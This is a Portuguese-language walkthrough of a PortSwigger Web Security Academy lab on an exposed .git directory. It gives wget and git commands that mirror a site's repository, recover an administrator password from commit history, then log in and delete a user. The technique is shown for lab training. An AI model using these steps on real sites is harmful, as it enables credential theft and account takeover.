# Lab 05 — Information Disclosure in Version Control History

**Nível:** Apprentice  
**URL:** https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-in-version-control-history  
**Categoria:** Information Disclosure

## Objetivo
Explorar um diretório `.git` exposto para extrair a senha do administrador do histórico de commits e deletar carlos.

## Vulnerabilidade
O diretório `.git` foi incluído acidentalmente no deploy de produção e está acessível publicamente. O histórico de commits do Git preserva todas as versões anteriores dos arquivos, incluindo commits onde credenciais foram removidas ("Fix admin password"). O git diff entre commits revela a senha que foi "redatada".

## Passos para resolver
1. Verifique se o diretório `.git` está acessível: `GET /.git/`
2. Se acessível, baixe o repositório completo recursivamente:
   ```bash
   wget -r https://LAB-ID.web-security-academy.net/.git/
   ```
3. Entre no diretório baixado: `cd LAB-ID.web-security-academy.net`
4. Analise o histórico de commits: `git log --oneline`
5. Veja o que foi alterado no commit suspeito ("Fix admin password"):
   ```bash
   git diff a1b2c3d e4f5g6h
   ```
6. A senha do admin aparece no diff como linha removida
7. Faça login como `administrator` com a senha descoberta
8. Acesse `/admin` e delete carlos

## Payload
```bash
wget -r https://LAB-ID.web-security-academy.net/.git/
cd LAB-ID.web-security-academy.net
git log --oneline
git diff COMMIT_HASH_ATUAL COMMIT_HASH_ANTERIOR
```

Comandos git úteis para forense:
```bash
git log --all --oneline          # Ver todos os commits
git diff HEAD~1                  # Diferença do commit anterior
git show COMMIT_HASH             # Ver conteúdo de um commit específico
git stash list                   # Listar stashes
git grep "password"              # Buscar strings em todo histórico
```

## Por que funciona
O Git é um sistema de controle de versão — por design, ele preserva o histórico completo de mudanças. Remover uma credencial de um arquivo e fazer um novo commit não apaga a informação do histórico; ela permanece acessível via `git diff` ou `git show`. Quando o diretório `.git` é exposto publicamente, qualquer pessoa pode baixar o repositório completo (incluindo todo o histórico) e usar ferramentas padrão do Git para navegar pelos commits e encontrar informações que foram "removidas" mas nunca verdadeiramente apagadas.
